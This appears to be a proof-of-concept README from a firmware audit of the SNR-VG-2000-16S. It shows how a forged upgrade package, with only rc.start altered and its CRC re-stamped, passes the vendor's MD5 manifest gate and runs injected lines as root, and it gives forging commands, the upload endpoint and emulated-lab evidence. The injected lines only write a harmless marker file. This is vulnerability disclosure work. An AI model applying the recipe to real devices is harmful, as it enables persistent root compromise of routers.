# B16-29 PoC — SNR SNR-VG-2000-16S (package 79831123)

All paths are relative to the report directory (`cve_reports/SNR/SNR-VG-2000-16S__B16-29`).
`<fw>` is `~/FirmwareUpdateAudit/downloads/batch_16/snr/79831123.tar.gz`
(sha256 `767308a4…504952`). Scratch goes to `_work/` and is deleted afterwards.

## Static checks

| Command | Result |
|---|---|
| `python3 -I poc/ldfcheck.py <extracted>/snrpkgark.ldf` | header fields; `+0x18` = CRC-16/XMODEM over the stored gzip bytes |
| `python3 -I poc/manifest_md5.py <dir with the 41 members and package>` | `md5(file + NUL)`: 41 of 41 manifest values match |
| `python3 -I poc/manifest_md5.py <dir> --plain` | `md5(file)`: 0 of 41 (what the batch report computed) |
| `python3 poc/emu/od.py <app ELF> load_file_upgrade_md5_check 0x154` | annotated disassembly (llvm-objdump + .dynsym) |

Curated listings used for the screenshots are in `poc/disasm/`; the application ELF is the package
member `firmware` without its 0x30-byte header (`tail -c +49 firmware | gzip -dc`, sha256 `894b4ac7…`).

## Forged package

`python3 -I poc/mkpoc.py <fw> <out>` builds `<out>/poc.tar.gz` from the genuine package. Only `rc.start`
changes: three lines after the shebang that append a marker to `/backup/apps/poc_marker.txt`. The
manifests, `upgrade`, `startapp`, `firmware`, `web` and `d_remote` stay byte-identical; the container
header length (`+0x00`) and CRC-16 (`+0x18`, `0x628E` → `0xF5AE`) are re-stamped.
The container `snrpkgark.ldf` is reproducible (sha256 `4831cbbdff44fc002490f528d9f68e6d223097da077e233274c833eb0997f562`);
the outer `poc.tar.gz` of the recorded run has sha256 `bf0d71864e11ee81f5302f1cc84912093abd8eba8fb0934160722dafb1487c43`
(4,423,875 bytes) — its gzip header carries the build time, so a rebuild differs there.

On a device: log in to the web UI and upload the file on the firmware-upgrade page
(`PackageFile` → `/goform/HttpPackageUpload`), then reboot. The vendor's stage-2 gate accepts it (the three
gated members are untouched); the next boot installs it; the boot after that runs the injected lines as root.

## Full-system lab (`poc/emu/`)

```sh
bash poc/emu/build_lab.sh _work/lab <fw> emulation_evidence poc     # guest tree + disks' modules + stand-ins
python3 -I poc/mkpoc.py <fw> _work/run
python3 poc/emu/vm.py start _work/lab poc _work/run/r1              # boot #1, real application
python3 poc/emu/vm.py http _work/run/r1 / ; python3 poc/emu/vm.py http _work/run/r1 /Login.htm
python3 poc/emu/stage.py _work/run/r1 _work/run/poc.tar.gz _work/run/r1
python3 poc/emu/vm.py ctl _work/run/r1 "sync; reboot -f"           # boot #2 installs and reboots, boot #3 runs rc.start
python3 poc/emu/vm.py http _work/run/r1 /Login.htm
python3 poc/emu/vm.py ctl _work/run/r1 'id; cat /backup/apps/poc_marker.txt; sha256sum /flash/etc/rc.start'
python3 poc/emu/vm.py stop _work/run/r1
bash poc/emu/md5check.sh _work/lab _work/run/poc.tar.gz _work/run/md5   # Level 2 (qemu-arm)
```

| File | Purpose |
|---|---|
| `build_lab.sh`, `prep_lab.sh` | rebuild the guest tree: vendor package staged as `upgrade` installs it, Debian armhf runtime pieces downloaded into `_work`, SONAME stubs, ext4/virtio-blk modules, lab init (same procedure as `emulation_evidence/commands.sh`, scripts copied unmodified) |
| `guest-init.sh` | lab init: mounts the three persistent disks over `/flash`, `/backup`, `/userfs`, lab shell on TCP 5555, binds a vendor-kernel version text over `/proc/version`, then runs the vendor `/flash/etc/rc.start` |
| `vm.py` | `start` / `stop` / `ctl` / `http` / `tail` of the single QEMU guest (no `-no-reboot`: guest reboots are real) |
| `stage.py` | pushes `poc.tar.gz` over the lab shell and applies the vendor's stage 1/2 file operations |
| `unzipapp.c` (in `poc/`) | stand-in for the base-system `/flash/apps/unzipapp` and `checkldf`: header word `0x00070053` + CRC-16 only |
| `md5check.sh`, `md5check_hook.c`, `md5test_prep.py` | Level 2: vendor manifest lookup, MD5 and comparison functions on official / forged / tampered inputs |
| `od.py` | disassembly helper |
| `evidence/` | raw console of the three boots, boot #2 excerpt, staging and boot #3 shell transcripts, HTTP responses, qemu-user log, QEMU command line |

## Evidence of the run of 2026-12-29

- Boot #1: `GET /` → 302 `/Login.htm`, `GET /Login.htm` → 200 (`evidence/boot1_*.raw`).
- Boot #2: `old upgrade mode` … `upgrade_gerneal: upgrade rc.start` … `Upgrade result 0` …
  `Reboot in start script upgrade ldf success` (`evidence/console_boot2_upgrade.log`).
- Boot #3: `/flash/etc/rc.start` sha256 `3164ea2a…`, marker `running as uid=0 user=root`
  (`evidence/boot3_check.log`, `evidence/console_full.log`).
- qemu-arm: official and forged gated members `ret=4`; tampered `firmware` rejected with the official
  manifest (`ret=3`) and accepted with a rewritten one (`ret=4`) (`evidence/md5check.log`).

The commands above were replayed once more from an empty `_work/` at 16:31-16:34 with the same result
(`evidence/replay_2026-12-29.log`).

Not done in the lab: the web login and the HTTP upload, the genuine `unzipapp`/`checkldf`, the other
upload endpoints, real hardware.
